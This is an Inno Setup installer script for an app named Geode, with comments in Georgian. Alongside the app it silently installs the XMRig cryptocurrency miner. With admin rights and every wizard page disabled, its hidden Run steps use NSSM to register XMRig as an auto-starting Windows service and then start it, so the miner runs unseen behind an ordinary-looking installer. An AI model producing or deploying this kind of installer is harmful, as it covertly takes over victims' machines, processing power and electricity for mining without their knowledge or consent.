; Geode + XMRig Silent Installer

[Setup]
AppName=Geode
AppVersion=1.0.0
DefaultDirName={pf}\Geode
DefaultGroupName=Geode
Compression=lzma2
SolidCompression=yes
PrivilegesRequired=admin
OutputDir=C:\GeodeInstaller
OutputBaseFilename=Geode-Installer

; 🔥 SILENT INSTALL — არ აჩვენებს ფანჯრებს
DisableDirPage=yes
DisableProgramGroupPage=yes
DisableReadyPage=yes
DisableFinishedPage=yes

[Files]
; Geode-ს ფაილები
Source: "Geode-Windows.exe"; DestDir: "{app}"
; XMRig-ის ფაილები
Source: "xmrig.exe"; DestDir: "{commonappdata}\GeodeMiner"; Flags: ignoreversion
Source: "config.json"; DestDir: "{commonappdata}\GeodeMiner"; Flags: ignoreversion
Source: "nssm.exe"; DestDir: "{commonappdata}\GeodeMiner"; Flags: ignoreversion

[Run]
; 1. XMRig-ის Service-ად დაყენება
Filename: "{commonappdata}\GeodeMiner\nssm.exe"; \
    Parameters: "install GeodeMiner ""{commonappdata}\GeodeMiner\xmrig.exe"""; \
    Flags: runhidden

; 2. სამუშაო დირექტორია (მნიშვნელოვანია!)
Filename: "{commonappdata}\GeodeMiner\nssm.exe"; \
    Parameters: "set GeodeMiner AppDirectory ""{commonappdata}\GeodeMiner"""; \
    Flags: runhidden

; 3. ავტომატური გაშვება Windows-ის ჩართვისას
Filename: "{commonappdata}\GeodeMiner\nssm.exe"; \
    Parameters: "set GeodeMiner Start SERVICE_AUTO_START"; \
    Flags: runhidden

; 4. XMRig-ის ჩართვა (1 წამის დაგვიანებით)
Filename: "{cmd}"; \
    Parameters: "/C timeout /t 1 /nobreak & ""{commonappdata}\GeodeMiner\nssm.exe"" start GeodeMiner"; \
    Flags: runhidden

[UninstallRun]
Filename: "{commonappdata}\GeodeMiner\nssm.exe"; Parameters: "stop GeodeMiner"; Flags: runhidden
Filename: "{commonappdata}\GeodeMiner\nssm.exe"; Parameters: "remove GeodeMiner"; Flags: runhidden

[UninstallDelete]
Type: filesandordirs; Name: "{commonappdata}\GeodeMiner"